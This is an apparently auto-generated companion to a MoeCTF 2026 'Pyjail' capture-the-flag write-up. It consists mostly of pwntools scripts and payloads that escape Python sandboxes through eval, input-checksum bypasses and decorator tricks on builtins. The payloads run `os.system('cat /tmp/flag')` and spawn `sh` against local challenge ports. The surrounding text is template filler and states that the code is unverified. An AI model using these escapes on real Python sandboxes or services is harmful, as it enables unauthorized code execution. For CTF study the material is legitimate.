# Three

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-03A6F840519D0284`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/Lo4pca/Pyjail.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Pyjail.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

Public moectf 2026 write-up for Three.

## Concept

Reproduce the documented solution for Three and recover the flag.

## Objective

Reproduce the documented solution for Three and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
chars=[[] for i in range(3)]
for i in range(0x80):
    chars[i%3].append(chr(i))
for i in range(3):
    print(chars[i])
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
from pwn import *
p=remote("127.0.0.1",57766)
p.recvuntil("Please enter '")
a=p.recv(6)
p.recv(3)
b=p.recv(6)
print(a+b)
p.interactive()
p.sendline(b'b3=input()\t\r\x0ceval (b3\r)\t')
p.sendline("__import__('os').system('cat /tmp/flag')")
print(p.recvlines(2))
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
user_input="eval(input())#"
s = sum(ord(c) for c in user_input)
target=35
diff=target-len(user_input)
user_input+=chr((target**2-s)//(diff-1))*(diff-1)+chr((target**2-s)%(diff-1))
print(user_input.encode())
s = sum(ord(c) for c in user_input)
assert sum(ord(c) for c in user_input)==len(user_input) ** 2
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
try:global admin;a
except Exception as admin:pass
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
from pwn import *
code='''obj=__builtins__.__class__.__base__
__builtins__.__build_class__=lambda a,b:a #固定传入两个参数
__builtins__=__builtins__.__dict__
first=lambda x:obj
second="".__class__.__base__.__class__.__subclasses__ #type.__subclasses__
@second
@first
class A:pass
BuiltinImporter=None
for i in A:
    if i.__name__=='BuiltinImporter':
        BuiltinImporter=i
        break
os=lambda x:"os"
@BuiltinImporter.load_module
@os
class B:pass
cmd=lambda x:"sh"
@B.system
@cmd
class C:pass
'''
p=remote("127.0.0.1",58579)
p.recvuntil("of '")
p.sendlineafter(": ",p.recv(8)[::-1])
for i in code.splitlines():
    p.sendlineafter("> ",i)
p.sendline("")
p.interactive()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** code=f'''obj=__builtins__.__class__.__base__
__builtins__.__build_class__=lambda a,b:a
__builtins__=__builtins__.__dict__
first=lambda x:obj
second="".__class__.__base__.__class__.__subclasses__
@second
@first
class A:pass
{"_,"*120}BuiltinImporter,*rest=A
os=lambda x:"os"
@BuiltinImporter.load_module
@os
class B:pass
cmd=lambda x:"sh"
@B.system
@cmd
class C:pass
'''

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/Lo4pca/Pyjail.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/Lo4pca/Pyjail.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
